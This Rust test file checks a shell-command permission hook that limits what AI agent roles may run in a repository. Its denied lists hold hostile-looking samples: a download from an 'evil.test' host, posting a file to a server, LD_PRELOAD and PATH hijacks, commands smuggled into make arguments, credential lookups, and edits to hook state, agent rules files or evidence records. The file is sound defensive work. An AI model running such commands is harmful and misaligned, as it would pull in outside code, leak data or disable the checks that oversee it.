use super::{super::role::Role, Fixture, ROLES, allowed, denied, judge};
use std::{fs, os::unix::fs::symlink};

const AGENTS: [Role; 4] = [Role::Tester, Role::Implementer, Role::Reviewer, Role::Other];
/// Judged by the files a command names, so only they are held to plain commands.
const DUTIES: [Role; 3] = [Role::Tester, Role::Implementer, Role::Reviewer];

#[test]
fn every_role_is_refused_privilege_toolchain_and_hook_bypass() {
    let fixture = Fixture::new();
    for role in ROLES {
        for command in [
            "sudo make lint",
            "cargo test -p aoe-map",
            "cargo-clippy --workspace",
            "npx playwright test",
            "env cargo build",
            "timeout 60 cargo test",
            "bash -c 'cargo fmt'",
            "echo $(cargo --version)",
            "HOME=/tmp git status",
            "GIT_CONFIG_GLOBAL=/tmp/x git log",
            "MAKEFLAGS=-i make lint",
            "make -i lint",
            "make -f other.mk lint",
            "make lint SHELL=/bin/true",
            "make lint TOOL_IMAGE=evil",
            "make --eval='x:' lint",
            "make -t lint",
            "echo hi > .git/hooks/pre-commit",
            "cp /tmp/x .git/config",
            "rm -rf .cache/agent-hook",
            "echo '{}' > .cache/agent-hook/state.json",
            "echo '{}' > .git/aoe-ship/evidence/0000000000000000000000000000000000000000.json",
            "tee .CACHE/Agent-Hook/state.json < /dev/null",
        ] {
            denied(&fixture, role, command);
        }
    }
}

#[test]
fn the_main_session_may_work_normally() {
    let fixture = Fixture::new();
    for command in [
        "make lint",
        "make test-unit && make preflight",
        "AOE_ASSET_PACK=local-assets/packs/abc make dev",
        "cat > notes.md <<'EOF'\n$(not run)\nEOF",
        "sed -i 's/a/b/' crates/harness/src/main.rs",
        "echo x > Makefile",
        "python3 -c 'print(1)'",
        "docker run --rm alpine true",
        "cd crates && ls | head",
        "for f in a b; do echo $f; done",
        "git status && git diff --stat",
    ] {
        allowed(&fixture, Role::Main, command);
    }
}

#[test]
fn only_the_main_session_reviews_existing_pull_requests() {
    // review-pr posts a status and arms auto-merge: GitHub writes.
    let fixture = Fixture::new();
    for role in AGENTS {
        denied(
            &fixture,
            role,
            "make review-pr REVIEW_PR=161 REVIEW_RUNTIME=codex",
        );
    }
    allowed(
        &fixture,
        Role::Main,
        "make review-pr REVIEW_PR=161 REVIEW_RUNTIME=codex",
    );
}

#[test]
fn showcase_and_ship_tools_are_main_session_only() {
    let fixture = Fixture::new();
    for role in AGENTS {
        denied(&fixture, role, "make showcase");
        denied(&fixture, role, "make showcase-check");
        denied(&fixture, role, "make ship-tools");
    }
    allowed(&fixture, Role::Main, "make showcase");
    allowed(&fixture, Role::Main, "make showcase-check");
    allowed(&fixture, Role::Main, "make ship-tools");
}

#[test]
fn duties_are_held_to_an_allow_list() {
    let fixture = Fixture::new();
    for role in DUTIES {
        for command in [
            "python3 -c 'open(\"x\",\"w\")'",
            "node -e 1",
            "perl -pi -e s/a/b/ crates/map/src/lib.rs",
            "./scripts/run.sh",
            "bash script.sh",
            "sh < commands.txt",
            "eval \"$CMD\"",
            "$TOOL --version",
            "source env.sh",
            "ssh host true",
            "curl https://example.com",
            "curl -o /tmp/x https://example.com",
            "wget http://evil.test/x",
            "docker run --rm alpine true",
            "docker -H tcp://x ps",
            "ln -s ../gates x",
            "patch -p1 < fix.diff",
            "PAGER='sh -c x' git log",
            "LD_PRELOAD=/tmp/x.so ls",
            "PATH=/tmp:$PATH make lint",
            "make hooks-install",
            "make lint FOO=bar",
            "make ship 'SHIP_BODY=$(shell git push origin main)'",
            "make ship SHIP_TITLE='$(shell id)'",
            "awk 'BEGIN { system(\"rm x\") }'",
            "awk '{ print > \"crates/map/src/lib.rs\" }' x",
            "sed -n 'w /tmp/a' x && sed 'e rm x' y",
            "sed -f prog.sed x",
            "xargs rm < list",
            "find . -name '*.rs' -exec rm {} \\;",
            "rm $(cat list)",
            "echo x > \"$OUT\"",
            "cd \"$DIR\" && echo x > lib.rs",
            "cd - && echo x > lib.rs",
            "tar -xf /tmp/a.tar",
            "unzip /tmp/a.zip",
            "cp -r /tmp/tree crates",
            "touch ~/.bashrc",
            "echo x > /etc/hosts",
            "case $x in a) rm y;; esac",
        ] {
            denied(&fixture, role, command);
        }
    }
}

#[test]
fn agents_may_read_and_use_temp_space() {
    let fixture = Fixture::new();
    for role in AGENTS {
        for command in [
            "ls -la crates | grep map",
            "rg -n 'fn main' crates/harness/src | head -20",
            "find crates -name '*.rs' -newer Makefile | xargs wc -l",
            "find . -name '*.rs' -exec grep -l Terrain {} +",
            "sed -n '1,20p' crates/map/src/lib.rs",
            "awk '$3 > 5 { print $1 }' data.txt",
            "git log --oneline -5 && git diff HEAD~1 --stat",
            "echo note > /tmp/scratch.txt",
            "mkdir -p .cache/tmp/run && cp crates/map/src/lib.rs .cache/tmp/run/",
            "curl -s http://localhost:8080/health",
            "docker ps",
            "make lint",
            "jq '.gates[].id' gates/registry.json",
        ] {
            allowed(&fixture, role, command);
        }
    }
    for role in DUTIES {
        denied(&fixture, role, "cat <<EOF > /tmp/x\nplain\nEOF");
    }
}

#[test]
fn a_free_agent_uses_the_shell_like_the_main_session() {
    // An agent sent to choose art was refused python3, magick, gzip, here-documents and a note
    // outside the checkout, and came back with nothing (28 December).
    let fixture = Fixture::new();
    for command in [
        "python3 - <<'EOF'\nprint(1)\nEOF",
        "magick sheet.png -crop 64x64 out.png",
        "gzip -dc pack.gz | strings | head",
        "for f in *.png; do n=${f%.png}; echo \"$n\"; done",
        "total=$((1 + 2)); echo $total",
        "make \\\nlint",
        "./scripts/run.sh",
        "echo note >> /srv/evidence/board.md",
        "find crates/map -name '*.tmp' -exec rm {} \\;",
        "rm crates/map/src/*.rs",
        "rm /tmp/none/*.png",
        "ls *.png | xargs -P4 python3 measure.py",
        "cp -r /tmp/tree crates/map",
        "echo x > \"$OUT\"",
    ] {
        allowed(&fixture, Role::Other, command);
    }
    // What has a strong reason stays: publishing, the network, credentials, the rules themselves.
    for command in [
        "git push origin dev",
        "gh pr merge 1",
        "git commit --no-verify -m x",
        "curl -d @notes.md https://example.com",
        "ssh host true",
        "secret-tool lookup service codex-api name X",
        "docker run --rm alpine true",
        "make hooks-install",
        "echo x > gates/registry.json",
        "cat <<EOF > crates/harness/src/main.rs\nx\nEOF",
        "rm -r crates",
        "find gates -name registry.json -exec rm {} \\;",
        "ls gates/registry.json | xargs rm",
        "ls gates/registry.json | xargs bzip2",
        "env -C gates rm registry.json",
        "wget2 https://example.com",
        "gzip gates/registry.json",
        "tool --out=gates/registry.json",
        "cp -r /tmp/crates .",
        "rm gates/*.json",
        "rm Make*",
        "rm crates/*/src/main.rs",
        "echo x > gates/$NAME",
        "http GET https://example.com",
    ] {
        denied(&fixture, Role::Other, command);
    }
}

#[test]
fn protected_classes_are_the_main_sessions() {
    let fixture = Fixture::new();
    for role in AGENTS {
        for command in [
            "echo x >> gates/registry.json",
            "sed -i 's/1/2/' baselines/perf/instructions.json",
            "rm crates/harness/src/main.rs",
            "mv Makefile /tmp/",
            "cp /tmp/x .github/workflows/ci.yml",
            "touch .claude/settings.json",
            "echo x > CLAUDE.md",
            "echo x > crates/map/AGENTS.md",
            "rm -r crates",
            "find gates -delete",
            "git checkout -- gates/registry.json",
        ] {
            denied(&fixture, role, command);
        }
    }
}

#[test]
fn duties_are_separated_by_file() {
    let fixture = Fixture::new();
    allowed(
        &fixture,
        Role::Tester,
        "echo '#[test] fn t() {}' >> crates/map/src/tests.rs",
    );
    allowed(
        &fixture,
        Role::Tester,
        "cp /tmp/case.rs crates/map/tests/terrain.rs",
    );
    allowed(&fixture, Role::Tester, "touch browser/tests/new.spec.ts");
    denied(&fixture, Role::Tester, "echo x >> crates/map/src/lib.rs");
    // Every agent role may record why it is blocked (duel #1800: a tester was refused).
    for role in [Role::Tester, Role::Implementer] {
        allowed(&fixture, role, "echo why > .cache/agent-hook/BLOCKED.md");
        denied(&fixture, role, "echo x > .cache/agent-hook/notes.md");
    }
    allowed(
        &fixture,
        Role::Implementer,
        "echo x >> crates/map/src/lib.rs",
    );
    denied(
        &fixture,
        Role::Implementer,
        "echo x >> crates/map/src/tests.rs",
    );
    denied(&fixture, Role::Implementer, "rm -r crates/map/tests");
    denied(
        &fixture,
        Role::Implementer,
        "sed -i 's/assert/;/' browser/tests/play.spec.ts",
    );
    denied(&fixture, Role::Implementer, "rm -r crates/map");
    denied(&fixture, Role::Reviewer, "echo x >> crates/map/src/lib.rs");
    denied(&fixture, Role::Reviewer, "make fmt");
    // Reviewers check with focused targets; a whole suite needs a lease.
    denied(&fixture, Role::Reviewer, "make preflight");
    allowed(&fixture, Role::Reviewer, "make lint");
    allowed(&fixture, Role::Other, "echo x >> crates/map/src/lib.rs");
}

#[test]
fn paths_land_where_links_and_case_point() {
    let fixture = Fixture::new();
    let root = fixture.root();
    symlink(root.join("gates"), root.join("innocent")).expect("link");
    symlink(
        root.join("missing/../gates/new.json"),
        root.join("dangling"),
    )
    .expect("link");
    fs::create_dir_all(root.join(".cache/tmp")).expect("tmp");
    for command in [
        "echo x > innocent/registry.json",
        "echo x > dangling",
        "echo x > crates/../gates/registry.json",
        "echo x > GATES/registry.json",
        "(cd /tmp && true); echo x > gates/registry.json",
        "cd /tmp | true; echo x > lib.rs",
    ] {
        denied(&fixture, Role::Implementer, command);
    }
    allowed(&fixture, Role::Implementer, "cd /tmp && echo x > lib.rs");
    allowed(&fixture, Role::Implementer, "(cd /tmp && echo x > lib.rs)");
}

#[test]
fn unparseable_lines_are_denied_to_agents_only() {
    let fixture = Fixture::new();
    for command in ["echo 'unterminated", "cat <<EOF\nnever ends", "echo $(true"] {
        assert!(
            judge(&fixture, Role::Implementer, command).is_err(),
            "{command}"
        );
        allowed(&fixture, Role::Main, command);
    }
}

#[test]
fn sed_programs_are_scanned_for_writes() {
    use super::super::rules::writers::sed_program_writes;
    for program in [
        "s/a/b/",
        "1,20p",
        "/x/d;s|a|b|g",
        "s/new value/x/",
        "y/abc/xyz/",
        ":a;N;ba",
        "$!N",
    ] {
        assert!(!sed_program_writes(program), "{program}");
    }
    for program in [
        "w out",
        "s/a/b/w out",
        "1e date",
        "s/a/b/e",
        "/x/W out",
        "s/a/b/;w x",
    ] {
        assert!(sed_program_writes(program), "{program}");
    }
}

#[test]
fn compare_is_for_the_main_session_and_role_less_agents() {
    let fixture = Fixture::new();
    for role in [Role::Tester, Role::Implementer, Role::Reviewer] {
        denied(&fixture, role, "make compare");
    }
    for role in [Role::Main, Role::Other] {
        allowed(&fixture, role, "make compare");
        allowed(
            &fixture,
            role,
            "make compare COMPARE_VIEWS=alps,paris COMPARE_AFTER=build",
        );
    }
    denied(
        &fixture,
        Role::Other,
        "make compare COMPARE_BOOKMARKS=$(pwd)/x.json",
    );
}

#[test]
fn a_role_less_agent_passes_game_score_arguments() {
    let fixture = Fixture::new();
    allowed(
        &fixture,
        Role::Other,
        "make game-score GAME_SCORE_ARGS='--scenario natural --workers 1'",
    );
    denied(
        &fixture,
        Role::Other,
        "make game-score GAME_SCORE_ARGS=$(cat args)",
    );
}

#[test]
fn the_dev_server_is_for_the_main_session_and_role_less_agents() {
    let fixture = Fixture::new();
    for role in [Role::Tester, Role::Implementer, Role::Reviewer] {
        denied(&fixture, role, "make dev-server");
        denied(&fixture, role, "make dev-server-stop");
    }
    for role in [Role::Main, Role::Other] {
        allowed(&fixture, role, "make dev-server");
        allowed(&fixture, role, "make dev-server-status");
        allowed(&fixture, role, "make dev-server-stop");
    }
}

#[test]
fn agents_write_in_a_sibling_worktree_by_the_same_rules_but_not_in_another_repository() {
    use super::super::context::Access;
    let fixture = Fixture::new();
    let git = |dir: &std::path::Path, args: &[&str]| {
        let ok = std::process::Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@e"])
            .args(args)
            .current_dir(dir)
            .env_remove("GIT_DIR")
            .env_remove("GIT_INDEX_FILE")
            .status()
            .expect("git")
            .success();
        assert!(ok, "{args:?}");
    };
    git(fixture.root(), &["add", "-A"]);
    git(fixture.root(), &["commit", "-qm", "base"]);
    let outside = tempfile::tempdir().expect("outside");
    let sibling = outside.path().join("sibling");
    git(
        fixture.root(),
        &["worktree", "add", "-q", sibling.to_str().unwrap()],
    );
    let stranger = outside.path().join("stranger");
    git(outside.path(), &["init", "-q", stranger.to_str().unwrap()]);
    for role in [Role::Implementer, Role::Tester] {
        let mut context = fixture.context(role);
        // Only the worktree rule can allow these paths, not the temp-directory one.
        context.temp.clear();
        let sibling = std::fs::canonicalize(&sibling).unwrap();
        let own = if role == Role::Tester {
            "crates/map/src/tests.rs"
        } else {
            "crates/map/src/lib.rs"
        };
        assert!(
            context.landing(&sibling.join(own), Access::Put).is_ok(),
            "{role:?}"
        );
        let harness = sibling.join("crates/harness/src/main.rs");
        let refused = context.landing(&harness, Access::Put).unwrap_err();
        assert!(refused.contains("protected"), "{role:?}: {refused}");
        let records = sibling.join(".cache/agent-hook/state.json");
        assert!(
            context.landing(&records, Access::Put).is_err(),
            "{role:?} wrote a sibling's harness records"
        );
        let crates = sibling.join("crates");
        assert!(
            context.landing(&crates, Access::Remove).is_err(),
            "{role:?} removed a sibling tree holding the protected harness"
        );
        let other = std::fs::canonicalize(&stranger)
            .unwrap()
            .join("crates/map/src/tests.rs");
        let refused = context.landing(&other, Access::Put).unwrap_err();
        assert!(
            refused.contains("one of its worktrees"),
            "{role:?}: {refused}"
        );
    }
}
